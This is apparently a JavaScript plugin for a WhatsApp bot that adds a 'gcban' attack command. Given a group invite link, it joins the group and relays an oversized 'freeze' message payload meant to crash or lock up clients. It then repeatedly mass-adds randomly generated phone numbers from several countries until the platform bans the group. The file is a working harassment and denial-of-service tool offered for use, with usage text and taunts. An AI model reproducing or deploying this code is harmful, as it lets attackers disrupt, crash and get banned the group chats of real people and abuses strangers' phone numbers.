import { Module } from "../lib/plugins.js";


const sleep = (ms) => new Promise((resolve) => setTimeout(resolve, ms));

const COUNTRY_PREFIXES = [
  { prefix: "62", min: 800000000, max: 899999999, label: "ID" },   // Indonesia
  { prefix: "1",  min: 2000000000, max: 9999999999, label: "US" }, // USA/Canada
  { prefix: "91", min: 7000000000, max: 9999999999, label: "IN" }, // India
  { prefix: "55", min: 1100000000, max: 9999999999, label: "BR" }, // Brazil
  { prefix: "234", min: 7000000000, max: 9999999999, label: "NG" },// Nigeria
  { prefix: "92", min: 3000000000, max: 3999999999, label: "PK" }, // Pakistan
  { prefix: "44", min: 7000000000, max: 7999999999, label: "UK" }, // UK
  { prefix: "20", min: 1000000000, max: 1299999999, label: "EG" }, // Egypt
];

function pickCountry() {
  return COUNTRY_PREFIXES[Math.floor(Math.random() * COUNTRY_PREFIXES.length)];
}

function randomMultiNumber() {
  const c = pickCountry();
  const n = Math.floor(c.min + Math.random() * (c.max - c.min + 1));
  return `${c.prefix}${n}@s.whatsapp.net`;
}

async function resolveGroupJid(sock, raw) {
  const value = String(raw || "").trim();
  if (!value) return "";
  if (value.endsWith("@g.us")) return value;

  let invite = "";
  if (value.includes("chat.whatsapp.com/")) {
    invite = value.split("chat.whatsapp.com/")[1]?.split("?")[0] || "";
  } else {
    invite = value
      .replace(/^https?:\/\//i, "")
      .replace(/.*chat\.whatsapp\.com\//i, "")
      .split("?")[0]
      .trim();
  }

  if (!invite) return "";
  if (typeof sock?.groupAcceptInvite !== "function") return "";

  try {
    const result = await sock.groupAcceptInvite(invite);
    const jid = String(result ?? "").trim();
    return jid.endsWith("@g.us") ? jid : "";
  } catch (err) {
    console.log("[GCBAN] Invite resolve failed:", err?.message || err);
    return "";
  }
}

function progressBar(percent) {
  const total = 10;
  const filled = Math.round((percent / 100) * total);
  const empty = total - filled;
  return `\`${percent}%\` ${"█".repeat(filled)}${"░".repeat(empty)} \`100%\``;
}

function buildFreezePayload() {
  return {
    groupStatusMessageV2: {
      message: {
        interactiveMessage: {
          body: { text: "The Anonymous team" },
          nativeFlowMessage: {
            buttons: "@RenaOffc".repeat(5000),
          },
          contextInfo: {
            quotedMessage: { stickerPackMessage: {} },
          },
        },
      },
    },
  };
}

async function isGroupBanned(sock, groupJid) {
  const code = sock?.ws?.readyState;
  if (code === 3) return true;

  try {
    const metadata = await sock.groupMetadata(groupJid);
    if (!metadata || !metadata.participants || metadata.participants.length === 0) {
      return true;
    }
    return false;
  } catch (err) {
    const msg = String(err?.message || err || "").toLowerCase();
    const statusCode = err?.output?.statusCode ?? err?.data?.output?.statusCode;

    if (
      statusCode === 401 ||
      statusCode === 403 ||
      statusCode === 404 ||
      msg.includes("forbidden") ||
      msg.includes("not-authorized") ||
      msg.includes("item-not-found") ||
      msg.includes("gone") ||
      msg.includes("not found") ||
      msg.includes("not in group") ||
      msg.includes("not a participant") ||
      (msg.includes("group") && msg.includes("banned"))
    ) {
      return true;
    }
    return false;
  }
}

async function fireAddsBurst(sock, groupJid, n) {
  const promises = [];
  for (let i = 0; i < n; i++) {
    const fakeJid = randomMultiNumber();
    promises.push(
      sock.groupParticipantsUpdate(groupJid, [fakeJid], "add").catch(() => {})
    );
  }
  await Promise.allSettled(promises);
}

function normalizeArgs(raw) {
  if (raw === undefined || raw === null) return [];
  if (Array.isArray(raw))
    return raw.map((v) => (typeof v === "string" ? v.trim() : v)).filter(Boolean);
  if (typeof raw === "string")
    return raw.trim().split(/\s+/).filter(Boolean);
  if (typeof raw === "object") {
    if (Array.isArray(raw.args)) return normalizeArgs(raw.args);
    if (typeof raw.args === "string") return normalizeArgs(raw.args);
  }
  return [];
}

function getMessageText(message) {
  if (!message) return "";
  const m = message.message || message.msg || message;
  return (
    m?.conversation ||
    m?.extendedTextMessage?.text ||
    m?.imageMessage?.caption ||
    m?.videoMessage?.caption ||
    m?.text ||
    (typeof m === "string" ? m : "") ||
    ""
  );
}

async function sendText(message, sock, chat, text) {
  try {
    if (typeof message?.send === "function") return await message.send(text);
  } catch {}
  try {
    if (chat && sock?.sendMessage)
      return await sock.sendMessage(chat, { text });
  } catch {}
  return null;
}

async function editText(sock, chat, key, text) {
  try {
    if (key && sock?.sendMessage && chat) {
      await sock.sendMessage(chat, { text, edit: key });
      return true;
    }
  } catch {}
  return false;
}

async function reactMessage(message, emoji) {
  try {
    if (typeof message?.react === "function") {
      await message.react(emoji);
      return true;
    }
  } catch {}
  return false;
}

Module({
  command: "gcban",
  aliases: ["rahi-attack", "gban", "gcban", "fuckgc"],
  package: "travas",
  description: "10x fast add-spam with multi-country numbers until group is banned",
})(async (message, sock, args) => {
  const looksLikeSock = (v) =>
    v &&
    typeof v === "object" &&
    (typeof v.sendMessage === "function" ||
      typeof v.groupParticipantsUpdate === "function");

  const looksLikeMessage = (v) =>
    v &&
    typeof v === "object" &&
    (typeof v.send === "function" ||
      typeof v.react === "function" ||
      v.message !== undefined ||
      v.msg !== undefined ||
      v.chat !== undefined);

  let realSock = null;
  let realMessage = null;
  let realArgs = [];

  if (looksLikeSock(sock)) {
    realSock = sock;
    realMessage = looksLikeMessage(message) ? message : null;
    realArgs = normalizeArgs(args);
  } else if (looksLikeSock(message)) {
    realSock = message;
    realMessage = looksLikeMessage(sock) ? sock : null;
    realArgs = normalizeArgs(args);
  } else if (looksLikeMessage(message)) {
    realMessage = message;
    realArgs = normalizeArgs(sock);
  } else if (Array.isArray(message)) {
    realArgs = normalizeArgs(message);
  }

  if (!realSock && realMessage?.sock) realSock = realMessage.sock;
  if (!realSock && realMessage?.client) realSock = realMessage.client;

  if (!realSock) {
    console.error("[GCBAN] No WhatsApp socket available.");
    return;
  }

  const chat =
    realMessage?.chat ||
    realMessage?.from ||
    realMessage?.key?.remoteJid ||
    realMessage?.message?.key?.remoteJid ||
    "";

  if (!realArgs.length) {
    const text = getMessageText(realMessage);
    const parts = text.trim().split(/\s+/).filter(Boolean);
    if (parts.length > 1) realArgs = parts.slice(1);
  }

  const rawGroup = String(realArgs[0] || "").trim();
  if (!rawGroup) {
    await reactMessage(realMessage, "⚠️");
    return sendText(
      realMessage,
      realSock,
      chat,
      `⚠️ *GC BAN — Usage*\n\n` +
        `\`/gcban <group_invite_link|group_jid>\`\n\n` +
        `*Examples:*\n` +
        `• \`/gcban https://chat.whatsapp.com/ABC123xyz\`\n` +
        `• \`/gcban 1234567890-123456@g.us\`\n\n` +
        `*fυ¢к уσυя мιи∂ вαву🌚✊🏻`
    );
  }

  const BATCH_SIZE = 50;
  const BATCHES_PER_ROUND = 3;
  const BATCH_DELAY_MS = 150;
  const ROUND_COOLDOWN_MS = 200;

  await reactMessage(realMessage, "⏳");
  const groupJid = await resolveGroupJid(realSock, rawGroup);

  if (!groupJid) {
    await reactMessage(realMessage, "❌");
    return sendText(
      realMessage,
      realSock,
      chat,
      `❌ *Invalid group target*\n\n` +
        `Send a valid WhatsApp invite link or \`@g.us\` group JID.`
    );
  }

  let statusMsg = null;
  try {
    statusMsg = await sendText(
      realMessage,
      realSock,
      chat,
      `🩸 *GC BAN — CODE BY RAHI X*\n\n` +
        `Group: \`${groupJid}\`\n` +
        `Mode: BALANCED STABILITY\n` +
        `⏳ Firing...`
    );
  } catch {}

  let round = 0;
  let totalAdds = 0;
  let banned = false;

  while (!banned && round < 25) {
    round++;

    try {
      const freezePayload = buildFreezePayload();
      await realSock.relayMessage(groupJid, freezePayload, {}).catch(() => {});
    } catch {}

    banned = await isGroupBanned(realSock, groupJid);
    if (banned) break;

    for (let batch = 0; batch < BATCHES_PER_ROUND; batch++) {
      const percent = Math.round(((batch + 1) / BATCHES_PER_ROUND) * 100);

      if (statusMsg?.key) {
        await editText(
          realSock,
          chat,
          statusMsg.key,
          `🩸 *GC BAN — ROUND ${round}*\n\n` +
            `Group: \`${groupJid}\`\n` +
            `Total adds fired: ${totalAdds}\n\n` +
            `${progressBar(percent)}`
        );
      }

      await fireAddsBurst(realSock, groupJid, BATCH_SIZE);
      totalAdds += BATCH_SIZE;

      await sleep(BATCH_DELAY_MS);
    }

    banned = await isGroupBanned(realSock, groupJid);
    if (!banned) {
      await sleep(ROUND_COOLDOWN_MS);
    }
  }

  const successText =
    `✅ *GC BAN EXECUTION FINISHED*\n\n` +
    `Group: \`${groupJid}\`\n` +
    `Total rounds: ${round}\n` +
    `Total adds fired: ${totalAdds}\n\n` +
    `⚡️ Powered By яαнι χм∂`;

  if (statusMsg?.key) {
    const edited = await editText(realSock, chat, statusMsg.key, successText);
    if (!edited) await sendText(realMessage, realSock, chat, successText);
  } else {
    await sendText(realMessage, realSock, chat, successText);
  }

  await reactMessage(realMessage, "✅");
});